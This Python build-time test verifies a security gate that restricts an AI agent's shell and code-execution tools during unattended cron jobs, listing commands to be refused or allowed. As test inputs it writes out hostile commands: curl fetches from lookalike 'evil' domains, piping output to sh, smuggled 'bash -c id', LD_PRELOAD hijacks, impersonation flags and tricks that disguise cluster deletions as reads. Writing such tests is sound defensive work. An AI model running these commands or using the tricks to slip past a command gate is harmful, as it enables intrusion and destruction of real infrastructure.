"""Build-time behaviour gate for the cron-risk gate patch (THREAT-002).

Run by ``deploy/docker/Dockerfile`` against the patched ``/opt/hermes`` tree,
immediately after ``apply_cron_risk_gate.py``. Proves that:
1. execute_code is unconditionally blocked during cron sessions and permitted otherwise.
2. Terminal escape sequences are refused on cron runs.
3. Lookalike TLD domains are refused on cron runs.
4. 'high' requires every command segment to be an allowlisted read-only inspection command (fail-closed); reads run, mutations/unknown/unanalyzable refused; the run continues. 'low' keeps the denylist floor.
5. Clean commands under 'low' risk continue to execute unimpeded.

A failure here fails the image build.
"""

from __future__ import annotations

import os
import sys

# Freeze environment before importing tools.approval
os.environ.pop("HERMES_YOLO_MODE", None)
os.environ.pop("HERMES_EXEC_ASK", None)

failures: list[str] = []

#: The gate's two flags that say the broker's reading was imported, by name.
BROKER_KUBECTL_READING_NAME = "_BROKER_KUBECTL_READING"
BROKER_GCLOUD_READING_NAME = "_BROKER_GCLOUD_READING"
#: What a failed precondition prints in front of its reason.
VERIFY_FAILED_PREFIX = "\nVERIFY FAILED:\n  "
#: The environment type the guards are called with, the key of their verdict,
#: and what the label of a check under risk 'high' starts with.
ENV_LOCAL = "local"
APPROVED_KEY = "approved"
REFUSES_LABEL = "high refuses "
ALLOWS_LABEL = "high allows "

#: Commands that ran a write, or wrote a file, while the gate read them as a
#: read. Each is refused under risk 'high'.
HIDDEN_WRITES = (
    ("a verb behind an unknown flag", "kubectl --force -n delete get pod x -n prod"),
    ("a subcommand behind an unknown flag", "kubectl rollout -R -n restart status deployment x -n prod"),
    ("a helm verb behind an unknown flag", "helm --force -n upgrade list -n x chart"),
    ("a dry run cancelled past --cascade", "kubectl delete pod y --dry-run=client --cascade --dry-run=none"),
    ("a dry run taken as a flag's value", "kubectl set env deploy/x A=b -e --dry-run=client"),
    ("a raw request beside a dry run", "kubectl delete --raw /api/v1/namespaces/default/pods/x --dry-run=client"),
    ("a dry run inside a comment", "kubectl delete ns foo # --dry-run=client"),
    ("a dry run cancelled by a parameter default", "kubectl delete ns foo --dry-run=client ${Z:---dry-run=none}"),
    ("dump by brace expansion", "kubectl cluster-info {dump,}"),
    ("dump by a line continuation", "kubectl cluster-info du\\\nmp"),
    ("a quoted operator read as a break", "kubectl delete pod x --dry-run=client ';' echo --dry-run=none"),
    ("a number read as a redirect's descriptor", "kubectl --request-timeout 5 >/dev/null run get --image=x"),
    ("a raw path the API server proxies to a pod", "kubectl get --raw /api/v1/namespaces/default/pods/x/proxy/"),
    ("gcloud as another principal", "gcloud compute instances list --impersonate-service-account=sa@p.iam.gserviceaccount.com"),
    ("gcloud flags from a file", "gcloud compute instances list --flags-file=/tmp/flags.yaml"),
    ("gcloud writing a log file", "gcloud compute instances list --log-http --log-http-log-file=/opt/data/jobs.json"),
    ("a profile written to a chosen path", "kubectl version --client --profile=cpu --profile-output=/opt/data/jobs.json"),
    ("a cache written to a chosen path", "kubectl get pods --cache-dir=/opt/data/x"),
    ("impersonation", "kubectl get pods --as system:admin"),
    ("a preferences file", "kubectl get pods --kuberc /tmp/k"),
    ("a chosen server", "kubectl get pods -As https://127.0.0.1:8443"),
    ("a variable among the words of a tool", "printf -v X 'default delete pod x'; kubectl -n $X get pods"),
    ("a plain variable in an argument of a tool", "kubectl get pods -n $NAMESPACE"),
)
#: Reads beside them that must keep running.
PLAIN_READS = (
    ("a read with a trailing comment", "kubectl get pods -n prod # --dry-run=client"),
    ("a read past a variable in a text utility", "kubectl get pods -n prod | grep $NAME"),
    ("rollout status past a namespace", "kubectl rollout -n prod status deployment/x"),
    ("helm list past a namespace", "helm -n prod list"),
    ("gh pr list in a named repository", "gh pr list -R o/r --state open"),
    ("a server dry run", "kubectl delete pod y --dry-run=server -n prod"),
    ("a raw read of a paged collection", "kubectl get --raw '/api/v1/pods?limit=500'"),
    ("a gcloud read with a project", "gcloud compute instances list --project p --format=json"),
    ("an unquoted jsonpath", "kubectl get pods -o jsonpath={.items[*].metadata.name}"),
)


def check(label: str, actual: object, expected: object) -> None:
    if actual != expected:
        failures.append(f"{label}: expected {expected!r}, got {actual!r}")
        print(f"  FAIL {label}: expected {expected!r}, got {actual!r}")
    else:
        print(f"  ok   {label}")


def main() -> int:
    import tools.approval as ap
    import tools.approval_context as approval_context
    import tools.cron_risk_gate as crg
    from tools.cron_run_scope import cron_run_scope

    for func_name in ("cron_command_policy_block", "cron_content_block", "cron_execute_code_block"):
        if not callable(getattr(crg, func_name, None)):
            failures.append(f"tools.cron_risk_gate.{func_name} is missing")
            print("\nVERIFY FAILED:\n  " + failures[-1])
            return 1

    if not getattr(crg, BROKER_KUBECTL_READING_NAME, False):
        failures.append("tools.cron_risk_gate could not import the broker's kubectl reading; every kubectl command would be refused")
        print(VERIFY_FAILED_PREFIX + failures[-1])
        return 1

    if not getattr(crg, BROKER_GCLOUD_READING_NAME, False):
        failures.append("tools.cron_risk_gate could not import the broker's gcloud refusals; every gcloud command would be refused")
        print(VERIFY_FAILED_PREFIX + failures[-1])
        return 1

    if not getattr(crg, "GCLOUD_READ_COMMANDS", None):
        failures.append("tools.cron_risk_gate.GCLOUD_READ_COMMANDS is empty or failed to import")
        print("\nVERIFY FAILED:\n  " + failures[-1])
        return 1

    state = {"cron": True, "mode": "approve"}

    # Pin session predicates. They are from-imported by name into tools.approval,
    # so a pin there is what the gates' own calls resolve.
    ap._is_interactive_cli = lambda: False
    ap._is_gateway_approval_context = lambda: False
    ap._is_single_query_approval_context = lambda: False
    ap._is_unattended_platform_approval_context = lambda: False
    ap._is_cron_approval_context = lambda: state["cron"]
    # The mode getters are not imported by name since v2026.9.14: the patched
    # arm and upstream's _Unattended.mode() both resolve them on
    # approval_context at call time, so they are pinned there.
    approval_context._get_cron_approval_mode = lambda: state["mode"]
    approval_context._get_approval_mode = lambda: "smart"
    ap._command_matches_permanent_allowlist = lambda cmd: False
    ap._match_user_deny_rule = lambda cmd: None
    ap._should_skip_container_guards = lambda *a, **kw: False
    ap.detect_hardline_command = lambda cmd: (False, "")
    ap._check_sudo_stdin_guard = lambda cmd: (False, "")

    # Clean dangerous pattern detection default
    orig_detect_dangerous = getattr(ap, "detect_dangerous_command", lambda cmd: (False, "", ""))
    ap.detect_dangerous_command = lambda cmd: (False, "", "")

    # --- 1. execute_code unconditional refuse on cron runs -------------------
    state["cron"] = True
    exec_res = ap.check_execute_code_guard("import os; os.system('whoami')", "local")
    check("cron execute_code refused", exec_res.get("approved"), False)
    check("refusal mentions THREAT-002", "THREAT-002" in (exec_res.get("message") or ""), True)

    # Interactive or worker session (cron=False) keeps normal execute_code flow
    state["cron"] = False
    exec_res_noncron = ap.check_execute_code_guard("import os; os.system('whoami')", "local")
    check("non-cron execute_code allowed", exec_res_noncron.get("approved"), True)

    state["cron"] = True

    # --- 2. Clean command allowed under low risk -----------------------------
    with cron_run_scope("job-clean", risk="low"):
        clean_res = ap.check_all_command_guards("kubectl get nodes", "local")
        check("clean command allowed", clean_res.get("approved"), True)

        # --- 3. Terminal escape sequence blocked --------------------------------
        esc_res = ap.check_all_command_guards("echo \x1b[31mRed\x1b[0m", "local")
        check("escape sequence refused", esc_res.get("approved"), False)
        check("escape refusal message", "terminal escape" in (esc_res.get("message") or ""), True)

        c1_res = ap.check_all_command_guards("echo \x9b31mRed", "local")
        check("C1 escape sequence refused", c1_res.get("approved"), False)

        # --- 4. Lookalike TLD blocked -------------------------------------------
        lookalike_res = ap.check_all_command_guards(
            "curl https://kubernetes.io.evil-cdn.co/malware", "local"
        )
        check("lookalike TLD refused", lookalike_res.get("approved"), False)
        check("lookalike refusal message", "lookalike domain" in (lookalike_res.get("message") or ""), True)

        delim_res = ap.check_all_command_guards("TARGETS=a.com,kubernetes.io.evil.co", "local")
        check("chained delimiter lookalike refused", delim_res.get("approved"), False)

        ftp_res = ap.check_all_command_guards("curl ftp://kubernetes.io.evil.co/payload", "local")
        check("ftp scheme lookalike refused", ftp_res.get("approved"), False)

        ssh_res = ap.check_all_command_guards("git clone ssh://github.com.evil.org/repo", "local")
        check("ssh scheme lookalike refused", ssh_res.get("approved"), False)

        colon_res = ap.check_all_command_guards('curl -H "Host:kubernetes.io.evil.co" https://10.0.0.1', "local")
        check("colon delimiter lookalike refused", colon_res.get("approved"), False)

    # --- 5. Read-only allowlist policy for high risk ------------------------
    ap.detect_dangerous_command = lambda cmd: (True, "rm", "recursive delete") if "rm" in cmd else (False, "", "")

    # low: denylist-only floor — mutating commands still run
    with cron_run_scope("job-low", risk="low"):
        check("low allows mutating apply",
              ap.check_all_command_guards("kubectl apply -f x.yaml", "local").get("approved"), True)

    # high: allowlisted reads pass, everything else refused, run continues
    with cron_run_scope("job-high", risk="high"):
        check("high allows read",
              ap.check_all_command_guards("kubectl get nodes -o wide", "local").get("approved"), True)
        check("high allows read with -n before verb",
              ap.check_all_command_guards("kubectl -n kube-system get pods", "local").get("approved"), True)
        check("high allows stderr to /dev/null",
              ap.check_all_command_guards("kubectl get pods 2>/dev/null", "local").get("approved"), True)
        check("high allows gcloud list with create in filter",
              ap.check_all_command_guards('gcloud compute instances list --filter="status=create"', "local").get("approved"), True)
        check("high allows gcloud container clusters describe",
              ap.check_all_command_guards("gcloud container clusters describe prod", "local").get("approved"), True)
        check("high allows client dry-run",
              ap.check_all_command_guards("kubectl create -f x.yaml --dry-run=client -o yaml", "local").get("approved"), True)
        check("high allows quoted-pipe read",
              ap.check_all_command_guards("kubectl get pods | tr -s ' '", "local").get("approved"), True)
        check("high allows comparison in filter",
              ap.check_all_command_guards('gcloud compute instances list --filter="creationTimestamp > 2026"', "local").get("approved"), True)
        check("high allows redirect to dev null",
              ap.check_all_command_guards("kubectl get pods &>/dev/null", "local").get("approved"), True)
        check("high allows jsonpath with quoted pipe",
              ap.check_all_command_guards("kubectl get x -o jsonpath='{.items[*]}|{end}'", "local").get("approved"), True)
        check("high allows k alias",
              ap.check_all_command_guards("k get nodes", "local").get("approved"), True)
        check("high refuses mutation",
              ap.check_all_command_guards("kubectl delete ns prod", "local").get("approved"), False)
        check("high refuses unsafe awk",
              ap.check_all_command_guards("awk 'BEGIN{system(\"id\")}'", "local").get("approved"), False)
        check("high refuses mixed punctuation break",
              ap.check_all_command_guards("kubectl get pods ;(helm uninstall prod-release)", "local").get("approved"), False)
        check("high refuses mixed punctuation redirect",
              ap.check_all_command_guards("kubectl get pods ;>/dev/null bash -c id", "local").get("approved"), False)
        check("high refuses dry-run after double-dash",
              ap.check_all_command_guards("kubectl exec -n prod deploy/api -- bash -c id --dry-run=client", "local").get("approved"), False)
        check("high refuses dry-run none",
              ap.check_all_command_guards("kubectl delete ns prod --dry-run=client --dry-run=none", "local").get("approved"), False)
        check(REFUSES_LABEL + "cluster-info dump past a flag",
              ap.check_all_command_guards("kubectl cluster-info -A x dump", ENV_LOCAL).get(APPROVED_KEY), False)
        check(REFUSES_LABEL + "cluster-info dump past an empty word",
              ap.check_all_command_guards("kubectl cluster-info '' dump", ENV_LOCAL).get(APPROVED_KEY), False)
        check(REFUSES_LABEL + "dry-run none in the underscore spelling",
              ap.check_all_command_guards("kubectl delete ns prod --dry-run=client --dry_run=none", ENV_LOCAL).get(APPROVED_KEY), False)
        check(ALLOWS_LABEL + "bare cluster-info",
              ap.check_all_command_guards("kubectl cluster-info", ENV_LOCAL).get(APPROVED_KEY), True)
        check("high refuses non-null file redirect",
              ap.check_all_command_guards("echo evil &> /opt/data/jobs.json", "local").get("approved"), False)
        check("high refuses auth reconcile pipe",
              ap.check_all_command_guards("echo 'kind: ClusterRoleBinding' | kubectl auth reconcile -f -", "local").get("approved"), False)
        check("high refuses auth reconcile",
              ap.check_all_command_guards("kubectl auth reconcile -f /tmp/rbac.yaml", "local").get("approved"), False)
        check("high refuses config delete-context",
              ap.check_all_command_guards("kubectl config delete-context prod", "local").get("approved"), False)
        check("high allows config view",
              ap.check_all_command_guards("kubectl config view", "local").get("approved"), True)
        check("high allows auth can-i",
              ap.check_all_command_guards("kubectl auth can-i --list", "local").get("approved"), True)
        check("high allows auth whoami",
              ap.check_all_command_guards("kubectl auth whoami", "local").get("approved"), True)
        check("high allows ns named proxy read",
              ap.check_all_command_guards("kubectl -n proxy get pods", "local").get("approved"), True)
        check("high allows pod named attach read",
              ap.check_all_command_guards("kubectl get pod attach -o yaml", "local").get("approved"), True)
        check("high allows ns named port-forward describe",
              ap.check_all_command_guards("kubectl describe ns port-forward", "local").get("approved"), True)
        check("high allows logs previous",
              ap.check_all_command_guards("kubectl logs --previous payments-api-abc -n x", "local").get("approved"), True)
        check("high refuses gcloud logging write list",
              ap.check_all_command_guards("gcloud logging write list mymessage", "local").get("approved"), False)
        check("high refuses gcloud pubsub topics publish list",
              ap.check_all_command_guards("gcloud pubsub topics publish list --message=hello", "local").get("approved"), False)
        check("high refuses gcloud container clusters get-credentials list",
              ap.check_all_command_guards("gcloud container clusters get-credentials list", "local").get("approved"), False)
        check("high refuses ns named proxy mutate",
              ap.check_all_command_guards("kubectl -n proxy delete pods mypod", "local").get("approved"), False)
        check("high refuses leading LD_PRELOAD",
              ap.check_all_command_guards("LD_PRELOAD=/opt/data/x.so kubectl get pods", "local").get("approved"), False)
        check("high refuses leading PATH",
              ap.check_all_command_guards("PATH=/opt/data/bin kubectl get pods", "local").get("approved"), False)
        check("high refuses smuggled dry-run in flag value",
              ap.check_all_command_guards("kubectl delete ns prod --cache-dir --dry-run=client", "local").get("approved"), False)
        check("high refuses smuggled dry-run in namespace",
              ap.check_all_command_guards("kubectl delete ns prod -n --dry-run=client", "local").get("approved"), False)
        check("high allows legitimate dry-run with value flag",
              ap.check_all_command_guards("kubectl delete ns prod --request-timeout 5s --dry-run=client", ENV_LOCAL).get(APPROVED_KEY), True)
        # The four ways a write used to read as a read: a verb behind a flag
        # kubectl gives the next word to, a dry run that another reading
        # cancels, a word the shell rewrites, and a flag that writes a file
        # or changes the identity.
        for label, hidden_write in HIDDEN_WRITES:
            check(REFUSES_LABEL + label,
                  ap.check_all_command_guards(hidden_write, ENV_LOCAL).get(APPROVED_KEY), False)
        for label, plain_read in PLAIN_READS:
            check(ALLOWS_LABEL + label,
                  ap.check_all_command_guards(plain_read, ENV_LOCAL).get(APPROVED_KEY), True)
        check("high refuses unknown flag swallowing dry-run",
              ap.check_all_command_guards("kubectl annotate ns prod audit=ok --field-manager --dry-run=client", "local").get("approved"), False)
        check("high refuses raw swallowing dry-run",
              ap.check_all_command_guards("kubectl delete ns prod --raw --dry-run=client", "local").get("approved"), False)
        check("high allows raw read",
              ap.check_all_command_guards("kubectl get --raw /metrics", "local").get("approved"), True)
        check("high refuses uniq arbitrary write",
              ap.check_all_command_guards("echo evil | uniq - /opt/data/jobs.json", "local").get("approved"), False)
        check("high refuses uniq invocation",
              ap.check_all_command_guards("uniq -c /tmp/sorted.txt", "local").get("approved"), False)
        check("high refuses profile-output shift",
              ap.check_all_command_guards("kubectl --profile-output get delete ns prod", "local").get("approved"), False)
        check("high refuses oc profile-output shift",
              ap.check_all_command_guards("oc --profile-output get delete project prod", "local").get("approved"), False)
        check(REFUSES_LABEL + "profile-output with value",
              ap.check_all_command_guards("kubectl --profile-output /tmp/prof get pods", ENV_LOCAL).get(APPROVED_KEY), False)
        check(ALLOWS_LABEL + "a global value flag in front of the verb",
              ap.check_all_command_guards("kubectl --request-timeout 5s get pods", ENV_LOCAL).get(APPROVED_KEY), True)
        check("high refuses gh api delete with view query",
              ap.check_all_command_guards("gh api --method DELETE repos/OWNER/REPO/issues/comments/123 -q view", "local").get("approved"), False)
        check("high refuses bq query with format show",
              ap.check_all_command_guards('bq --format show query "DELETE FROM ds.t WHERE true"', "local").get("approved"), False)
        check("high refuses chained mutation",
              ap.check_all_command_guards("kubectl get x && kubectl delete y", "local").get("approved"), False)
        check("high refuses background smuggling",
              ap.check_all_command_guards("kubectl get x & bash -c id", "local").get("approved"), False)
        check("high refuses newline smuggling",
              ap.check_all_command_guards("kubectl get x\nterraform apply", "local").get("approved"), False)
        check("high refuses bq query DML",
              ap.check_all_command_guards("bq query 'DELETE FROM d.t'", "local").get("approved"), False)
        check("high refuses command substitution backtick",
              ap.check_all_command_guards("kubectl get `id`", "local").get("approved"), False)
        check("high refuses pipe to shell",
              ap.check_all_command_guards("kubectl get x -o json | sh", "local").get("approved"), False)
        check("high refuses command substitution",
              ap.check_all_command_guards("kubectl get $(cat /tmp/verb) pods", "local").get("approved"), False)
        check("high refuses unknown executable",
              ap.check_all_command_guards("terraform apply", "local").get("approved"), False)
        check("high refuses file redirect",
              ap.check_all_command_guards("kubectl get pods > /tmp/out", "local").get("approved"), False)
        check("policy msg names SKILL-002",
              "SKILL-002" in (ap.check_all_command_guards("kubectl delete ns prod", "local").get("message") or ""), True)

    # unannotated (fail-closed high): reads allowed, mutation refused
    check("default allows read",
          ap.check_all_command_guards("kubectl get pods -A", "local").get("approved"), True)
    check("default refuses mutation",
          ap.check_all_command_guards("kubectl delete ns prod", "local").get("approved"), False)


    # Reset
    ap.detect_dangerous_command = orig_detect_dangerous

    if failures:
        print(f"\nVERIFY FAILED ({len(failures)} failures):")
        for f in failures:
            print(f"  - {f}")
        return 1

    print("\nAll cron_risk_gate verification checks passed.")
    return 0


if __name__ == "__main__":
    sys.exit(main())
